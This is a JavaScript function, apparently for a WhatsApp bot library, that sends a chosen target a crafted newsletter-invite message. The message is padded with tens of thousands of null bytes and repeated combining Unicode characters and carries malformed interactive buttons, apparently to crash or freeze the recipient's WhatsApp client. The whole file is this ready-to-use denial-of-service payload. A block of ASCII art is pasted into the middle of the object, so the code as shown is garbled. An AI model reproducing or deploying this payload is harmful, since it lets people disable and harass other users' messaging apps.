async function BlankPower(target) {
  try {
    const RealRuxs = "\u0000".repeat(20000);
    
    const message = {
      botInvokeMessage: {
        message: {
          newsletterAdminInviteMessage: {
            newsletterJid: "1@newsletter" 
            
██╗██╗██╗
██║██║██║
██║██║██║
╚═╝╚═╝╚═╝
██╗██╗██╗
╚═╝╚═╝╚═╝ 
██╗██╗██╗
██╗██╗██╗
██║██║██║
██║██║██║
╚═╝╚═╝╚═╝
██╗██╗██╗
╚═╝╚═╝╚═╝ 
██║██║██║
██║██║██║
╚═╝╚═╝╚═╝
██╗██╗██╗
╚═╝╚═╝╚═╝ 
            newsletterName: "Are you okay?" + 
              "҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝".repeat(12000) +
              "꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰꙰⃟꙰⃟꙰⃟꙰".repeat(12000),
            jpegThumbnail: null,
            caption: "Blank Ga Bang?" + 
              "⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟⃝⃞⃟".repeat(12000) +
             "҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝҉⃝ㅤᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃㅤᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃㅤᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃㅤᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃㅤᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ⃝ᡃ҉⃝҉⃝".repeat(12000),
            inviteExpiration: Date.now() + 9999999999,
            nativeFlowMessage: {
              buttons: [
                {
                  name: "palszofficial",
                  buttonParamsJson: JSON.stringify({
                    title: RealRuxs,
                    description: "Sayonara..",
                  }),
                },
                {
                  name: "order_payment",
                  buttonParamsJson: JSON.stringify({
                    order_id: "ORDER_" + Math.floor(Math.random() * 999999),
                    amount: "9999999",
                    currency: "IDR",
                    note: "Dark Atomic" + RealRuxs,
                  }),
                },
                {
                  name: "view_product",
                  buttonParamsJson: RealRuxs,
                },
                {
                  name: "address_message",
                  buttonParamsJson: RealRuxs,
                },
                {
                  name: "galaxy_message",
                  buttonParamsJson: RealRuxs,
                },
                {
                  name: "cta_url",
                  buttonParamsJson: RealRuxs,
                  url: "https://wa.me/stickerPack/VerseOffc",
                },
                {
                  name: "call_permission_request",
                  buttonParamsJson: RealRuxs,
                },
              ],
              messageParamsJson: "\n".repeat(1000),
            },
          },
          contextInfo: {
            remoteJid: target,
            participant: target,
            stanzaId: sock.generateMessageTag?.(),
          },
        },
      },
    };

    await sock.relayMessage(target, message, {
      userJid: target,
    });
  } catch (error) {
    console.log("error:\n" + error);
  }
}
